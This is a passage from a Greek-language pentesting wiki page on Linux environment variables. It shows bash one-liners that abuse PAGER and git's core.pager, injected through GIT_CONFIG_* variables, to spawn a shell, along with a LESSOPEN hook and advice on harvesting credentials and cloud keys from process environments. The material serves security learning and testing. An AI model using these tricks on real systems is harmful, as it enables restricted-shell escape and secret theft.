- `LESSOPEN`, `LESSCLOSE`: ορίστε προεπεξεργαστές/μετεπεξεργαστές που εκτελούνται όταν το `less` ανοίγει ένα αρχείο.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Το Git υποστηρίζει επίσης **εισαγωγή ρυθμίσεων μόνο μέσω περιβάλλοντος** , χωρίς εγγραφή στον δίσκο, μέσω των `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, και `GIT_CONFIG_VALUE_<n>`:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

Από την οπτική γωνία της μετα-εκμετάλλευσης, να θυμάστε επίσης ότι τα κληρονομημένα περιβάλλοντα συχνά περιέχουν **διαπιστευτήρια**, **ρυθμίσεις διακομιστή μεσολάβησης**, **διακριτικά υπηρεσιών** ή **κλειδιά νέφους**. Ανατρέξτε στην ενότητα [Μετα-εκμετάλλευση στο Linux](../post-exploitation/README.md) για `/proc/<PID>/environ` και αναζήτηση των `systemd` `Environment=`.

### PS1

Αλλάξτε την εμφάνιση της γραμμής εντολών.

[**Αυτό είναι ένα παράδειγμα**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1: Αυτό είναι ένα παράδειγμα](<../images/image (897).png>)

Απλός χρήστης:

![PERL5OPT & PERL5LIB - PS1: Μία, δύο και τρεις εργασίες στο παρασκήνιο](<../images/image (740).png>)

Μία, δύο και τρεις εργασίες στο παρασκήνιο:

![PERL5OPT & PERL5LIB - PS1: Μία, δύο και τρεις εργασίες στο παρασκήνιο](<../images/image (145).png>)

Μία εργασία στο παρασκήνιο, μία σε αναστολή και η τελευταία εντολή δεν ολοκληρώθηκε σωστά:

![PERL5OPT & PERL5LIB - PS1: Μία εργασία στο παρασκήνιο, μία σε αναστολή και η τελευταία εντολή δεν ολοκληρώθηκε σωστά](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Εγχειρίδιο GNU Bash - Αρχεία εκκίνησης του Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - LPE στο needrestart](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Τεκμηρίωση CLI του Node.js - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Συνήθεις μεταβλητές περιβάλλοντος - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables - Τοπική κλιμάκωση προνομίων στο ld.so της glibc - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [Εγχειρίδιο GNU Bash - Μεταβλητές Bash (`PS4`) και το ενσωματωμένο Set (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - Η ενσωματωμένη breakpoint() και η PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Τεκμηρίωση του Vim - starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [σχετικά με το PSModulePath και την αυτόματη φόρτωση μονάδων PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [Ρυθμίσεις διαμόρφωσης εντοπισμού σφαλμάτων και δημιουργίας προφίλ .NET (μεταβλητές προφίλ `CORECLR_`/`DOTNET_`/`COR_`)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
